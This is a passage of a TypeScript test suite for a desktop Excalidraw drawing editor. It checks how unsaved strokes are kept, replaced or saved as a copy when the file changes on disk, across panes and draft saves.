      const notice = createDrawingNotices({
        rootPathOf: (id) => t.rootPaths().get(id), confirmDrop: async () => true,
        saveAs: { pick: async () => copyTo, write: async (path, content) => { disk.set(path, content); }, tell: () => {}, platform: "Linux x86_64" },
      })(t.paneManager.panes()[0]!)!;
      const [keep, useDisk, copy] = notice.actions;
      return { keep: keep!, useDisk: useDisk!, copy: copy! };
    }
    /** The person draws, and the file is another one before it is written. */
    async function held() {
      const t = await app();
      await t.open(one);
      await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
      disk.set(PATH, NEXT);
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      // The question of the exit has the text that would be lost.
      expect(drawingFiles.heldChanges().map(({ content }) => JSON.parse(content))).toEqual([mine("#ffc9c9", "one", "drawn")]);
      return t;
    }

    it("Save a copy takes the rest of the new file", async () => {
      const t = await held();
      buttons(t, "/a/copy.excalidraw").copy.run();
      await settle();
      expectFile("/a/copy.excalidraw", mine("#ffc9c9", "one", "drawn"));
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      drawingFiles.replaced(PATH);
    });

    it("Keep mine takes the rest of the file of that moment, also after more strokes", async () => {
      const t = await held();
      await t.pane.guest()!.save(stroke("#ffffff", "one", "more"));
      const expectWaiting = () =>
        expect(JSON.stringify(JSON.parse(drawingFiles.unsaved(PATH)!))).toBe(JSON.stringify(mine("#ffffff", "one", "more")));
      // At once, and after the next look at the file.
      expectWaiting();
      await written();
      expectWaiting();
      // No event tells about this one.
      disk.set(PATH, NEXT.replace("MIT", "GPL"));
      buttons(t).keep.run();
      await written();
      expectFile(PATH, { ...mine("#ffffff", "one", "more"), license: "GPL" });
      expect(drawingFiles.isHeld(PATH)).toBe(false);
    });

    it("Keep mine over a file that is broken by then, or cannot be read, still writes", async () => {
      const t = await held();
      disk.set(PATH, "{ cut");
      buttons(t).keep.run();
      await written();
      expectFile(PATH, mine("#ffc9c9", "one", "drawn"));
      disk.set(PATH, NEXT);
      await t.pane.guest()!.save(stroke("#ffffff", "again"));
      await written();
      before = (command) => { if (command === "read_file") throw "locked"; };
      buttons(t).keep.run();
      await written();
      expectFile(PATH, mine("#ffffff", "again"));
    });

    it("a change dropped while Keep mine reads the file does not come back, and the next one asks again", async () => {
      const t = await held();
      const reading = gate();
      before = (command) => (command === "read_file" ? reading.promise : undefined);
      buttons(t).keep.run();
      await settle();
      drawingFiles.replaced(PATH);
      reading.open();
      await written();
      expect([disk.get(PATH), writes()]).toEqual([NEXT, []]);
      await t.pane.guest()!.save(stroke("#ffffff", "next"));
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      drawingFiles.replaced(PATH);
    });

    it("the host takes the file while Keep mine reads it: nothing is written, and the choice is over", async () => {
      const t = await held();
      const reading = gate();
      before = (command) => (command === "read_file" ? reading.promise : undefined);
      buttons(t).keep.run();
      await settle();
      const host = drawingFiles.open(PATH, () => {});
      host.discard();
      reading.open();
      await written();
      expect([disk.get(PATH), writes()]).toEqual([NEXT, []]);
      await t.pane.guest()!.save(stroke("#ffffff", "next"));
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      host.close();
      await written();
      drawingFiles.replaced(PATH);
    });

    it("while a save reads it, with the drawing in two panes: the choice covers both", async () => {
      const { t, other } = await twoPanes();
      const reading = gate();
      before = (command) => (command === "read_file" ? reading.promise : undefined);
      await t.pane.guest()!.save(stroke("#fff9db", "one", "left"));
      await pass(450);
      disk.set(PATH, NEXT);
      await other.guest()!.save(stroke("#ffc9c9", "one", "right"));
      reading.open();
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH), writes()]).toEqual([NEXT, true, []]);
      buttons(t).keep.run();
      await written();
      expectFile(PATH, mine("#ffc9c9", "one", "right"));
      await t.pane.guest()!.save(stroke("#ffffff", "one", "left"));
      await written();
      expectFile(PATH, mine("#ffffff", "one", "left"));
    });

    it("the canvas read the new file: the next stroke keeps the rest of that one", async () => {
      const t = await held();
      buttons(t).useDisk.run();
      await settle();
      expect(t.pane.shapes()).toEqual(["theirs"]);
      await t.pane.guest()!.save(stroke("#ffffff", "theirs", "drawn"));
      await written();
      expectFile(PATH, mine("#ffffff", "theirs", "drawn"));
    });

    it("the file has the old text again: the rest is of the old one", async () => {
      await held();
      disk.set(PATH, FILE);
      drawingFiles.changedOnDisk((path) => path === PATH);
      await written();
      expectFile(PATH, fileWith("#ffc9c9", "one", "drawn"));
    });
  });

  it("the first file of a draft has what the canvas does not tell about it", async () => {
    vi.stubGlobal("Worker", class { postMessage() {} terminate() {} addEventListener() {} removeEventListener() {} });
    const system = invoke.getMockImplementation()!;
    invoke.mockImplementation(async (command, args) => {
      if (command === "save_file_dialog") return "/a/draft.excalidraw";
      if (command === "plugin:window|is_visible") return true;
      return ["get_startup_args", "ai_mcp_list_servers", "mcp_discover", "skills_discover"].includes(command) ? [] : system(command, args);
    });
    vi.stubGlobal("__TAURI_INTERNALS__", {
      invoke, transformCallback: () => 1, convertFileSrc: (path: string) => path,
      metadata: { currentWindow: { label: "main" }, currentWebview: { label: "main", windowLabel: "main" } },
    });
    const { App } = await import("../../../../apps/desktop/src/app.tsx");
    disposers.push(render(() => createComponent(App, {}), document.body.appendChild(document.createElement("div"))));
    const key = async (init: KeyboardEventInit) => {
      document.dispatchEvent(new KeyboardEvent("keydown", { bubbles: true, cancelable: true, ctrlKey: true, ...init }));
      for (let i = 0; i < 5; i += 1) await settle();
    };
    await key({ key: "p", shiftKey: true });
    [...document.querySelectorAll<HTMLElement>('[role="option"]')].find((el) => el.textContent?.includes("New Scratch: Excalidraw"))!
      .dispatchEvent(new MouseEvent("mousedown", { bubbles: true, cancelable: true, button: 0 }));
    for (let i = 0; i < 5; i += 1) await settle();
    const guest = document.querySelector("z-frame") as unknown as Guest;
    await guest.save({ ...stroke("#ffc9c9", "drawn"), appState: { viewBackgroundColor: "#ffc9c9", theme: "dark" } });
    await key({ key: "s" });
    await written();
    expect(read("/a/draft.excalidraw")).toEqual({
      type: "excalidraw", version: 2, source: "markdraw", elements: [{ id: "drawn" }],
      appState: { gridSize: null, viewBackgroundColor: "#ffc9c9" }, files: { pic: PICTURE },
    });
  }, 60_000);
});
